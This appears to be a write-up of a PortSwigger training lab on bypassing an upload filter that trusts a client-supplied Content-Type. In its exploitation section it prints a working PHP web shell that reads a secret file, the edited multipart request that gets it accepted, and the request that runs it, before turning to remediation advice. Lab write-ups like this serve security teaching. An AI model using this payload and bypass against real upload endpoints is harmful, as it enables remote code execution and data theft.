---
title: "PortSwigger Lab — Web Shell Upload via Content-Type Restriction Bypass"
date: 2026-12-15
tags:
  - writeup
  - portswigger
  - file-upload
  - remote-code-execution
  - web-shell
draft: false
---

> [!summary] Executive Summary
> Unlike [[1 - File Upload - Remote Code Execution via Web Shell Upload|Lab 1]], which applied no validation at all, this lab's avatar upload feature attempts to restrict uploads to `image/jpeg` and `image/png`. The flaw is that this check trusts a **client-controlled** value — the `Content-Type` field inside the multipart upload request — rather than inspecting the file's actual content. Uploading a PHP web shell with its true MIME type (`application/x-php`) is correctly rejected, but simply editing that one header field in the multipart body to read `image/png` is enough to sail straight past the filter while the file's actual `.php` extension and malicious contents are left completely untouched. The server then stores and later executes the file exactly as in Lab 1, again leaking `/home/carlos/secret` through the uploaded script.

## Reconnaissance & Enumeration

The lab description again targets `/home/carlos/secret`, but this time explicitly notes the upload function "relies on checking user-controllable input" to restrict file types:

![[fileupload2-1-lab-overview.png]]

A first attempt to upload a PHP web shell with its genuine MIME type is rejected outright:

![[fileupload2-2-php-blocked-mime-type.png]]

```
Sorry, file type application/x-php is not allowed
Only image/jpeg and image/png are allowed
Sorry, there was an error uploading your file.
```

This confirms the server performs *some* type check — the question is what it is actually inspecting. Sending a legitimate avatar upload to Burp Repeater shows the `Content-Type` of the overall multipart request, and more importantly reveals that the request carries a **separate, per-part** `Content-Type` field describing the uploaded file itself:

![[fileupload2-3-repeater-content-type-header.png]]

As a sanity check, resending the original request with a genuine JPEG unmodified confirms normal uploads succeed:

![[fileupload2-4-legit-jpg-uploaded.png]]

```
The file avatars/cachemem.jpg has been uploaded.
```

## Exploitation

As in Lab 1, a one-line PHP web shell was prepared and named `shell.php` directly:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

Submitting this through the avatar upload form and intercepting the resulting `POST /my-account/avatar` request in Burp Repeater shows the file's own multipart section:

```
Content-Disposition: form-data; name="avatar"; filename="shell.php"
Content-Type: application/x-php

<?php echo file_get_contents('/home/carlos/secret'); ?>
```

The only change needed is to edit this **one field** — the part's declared `Content-Type` — to a whitelisted value, while leaving the filename, extension, and malicious PHP payload completely untouched:

![[fileupload2-5-shell-php-image-png-bypass.png]]

```
Content-Disposition: form-data; name="avatar"; filename="shell.php"
Content-Type: image/png

<?php echo file_get_contents('/home/carlos/secret'); ?>
```

The server accepts this without complaint:

```
The file avatars/shell.php has been uploaded.
```

This confirms the filter checks only the attacker-supplied `Content-Type` string, not the actual bytes of the uploaded file — the file is stored under its real `.php` extension and, just as in Lab 1, remains directly executable once requested.

Switching to the Repeater tab holding the avatar-fetch request and replacing the filename with `shell.php` triggers execution of the uploaded script, returning carlos's secret directly in the response body:

![[fileupload2-6-get-shell-php-secret-leaked.png]]

```http
GET /files/avatars/shell.php HTTP/2

HTTP/2 200 OK
...
bDTGiLL1u12lrXHeZQcWNhepzwG641dQ
```

The secret is submitted through the lab's "Submit solution" dialog:

![[fileupload2-7-submit-solution-dialog.png]]

Confirming the lab as solved:

![[fileupload2-8-lab-solved.png]]

## Privilege Escalation

Not applicable — as in Lab 1, the web shell itself is arbitrary code execution in the web server's context; reading `carlos`'s secret is simply the lab's chosen proof of that compromise.

## Remediation

- **Never trust a client-supplied `Content-Type` (or any other client-supplied metadata) as the basis for a security decision.** The attacker controls every field in a multipart upload request, including this one — it carries no more trust than the filename or the file's own extension.
- **Validate file type by inspecting the actual file content** (magic bytes/file signature, or by attempting to decode it with an image-processing library and rejecting anything that fails) rather than any header or extension the client provides.
- **Store uploaded files outside the web root, or in a location where script execution is explicitly disabled**, exactly as recommended in Lab 1 — this remains the single most effective defense, since it renders a bypassed content-type check harmless even if every other control fails.
- **Re-encode or re-process uploaded images** through a trusted library before storing them, which strips any embedded non-image payload regardless of what filters were bypassed to get the file accepted in the first place.

## Lessons Learned

- This lab is a direct escalation from Lab 1: the developer clearly attempted to fix the "no validation at all" problem, but picked the easiest-to-implement check (trusting a request header) rather than the only one that actually matters (inspecting real file content). A broken fix can create a false sense of security that is, in practice, barely better than no fix at all.
- The general principle here — **never let the client tell the server what kind of data it is sending** — recurs constantly across web security: the same category of mistake underlies trusting a client-supplied `Content-Length`, `Content-Type` on an API request body, or even a `verify` cookie deciding which user's 2FA code is being checked (see [[6 - Authentication - 2FA Broken Logic|Authentication Lab 6]]). Any security-relevant decision based on attacker-controlled metadata, rather than the actual data or server-side state, is fragile by construction.
- Practically, this is one of the fastest file-upload bypasses to test for: whenever an upload is rejected by MIME type, simply editing the multipart `Content-Type` field for that part (leaving the filename and content alone) should always be the first bypass attempted before trying content obfuscation or more exotic techniques.
